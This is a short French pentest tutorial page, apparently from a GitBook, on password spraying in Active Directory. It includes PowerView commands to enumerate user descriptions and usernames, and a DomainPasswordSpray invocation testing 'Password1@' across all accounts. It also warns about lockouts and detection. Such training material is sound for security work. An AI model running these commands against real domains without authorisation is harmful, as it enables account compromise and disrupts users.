---
icon: key
---

# Pulvérisation de mots de passe

#### 1. Principe

Le password spraying consiste à tester un même mot de passe sur plusieurs comptes utilisateurs.

Contrairement à une attaque brute force classique, qui teste beaucoup de mots de passe sur un seul utilisateur, le password spraying teste généralement un faible nombre de mots de passe sur beaucoup d’utilisateurs.

Cette technique est utilisée pour identifier les comptes partageant le même mot de passe.

#### 2. Attention en environnement réel

En environnement réel, cette technique doit être utilisée avec beaucoup de prudence.

Des tentatives répétées d’authentification peuvent provoquer :

* le verrouillage de comptes ;
* des alertes de sécurité ;
* une détection par l’EDR, le SIEM ou l’équipe SOC ;
* un impact opérationnel sur les utilisateurs.

#### 3. Énumération des descriptions utilisateurs

Avant de lancer un password spraying, il peut être utile de consulter les descriptions des comptes utilisateurs.

Certaines descriptions peuvent contenir des informations sensibles, parfois même des mots de passe laissés par erreur.

Commande PowerView :

{% code overflow="wrap" %}
```powershell
Get-NetUser | select name,description
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3280).png" alt=""><figcaption></figcaption></figure>

#### 4. Chargement de DomainPasswordSpray

{% embed url="https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1" %}

{% code overflow="wrap" %}
```powershell
. .\DomainPasswordSpray.ps1
```
{% endcode %}

#### 5. Création d’une liste d’utilisateurs

On extrait la liste des utilisateurs du domaine dans un fichier texte :

{% code overflow="wrap" %}
```powershell
Get-NetUser | Select-Object -ExpandProperty name | Out-File C:\Users\user1\Desktop\users.txt
```
{% endcode %}

#### 6. Lancement du password spraying

On lance ensuite le password spraying avec le mot de passe choisi :

{% code overflow="wrap" %}
```powershell
Invoke-DomainPasswordSpray -UserList .\users.txt -Password "Password1@" -Verbose
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3281).png" alt=""><figcaption></figcaption></figure>

Cette commande teste le mot de passe `Password1@` sur les utilisateurs présents dans le fichier `users.txt`.

Si certains comptes utilisent ce mot de passe, l’outil les affichera comme authentifications réussies.
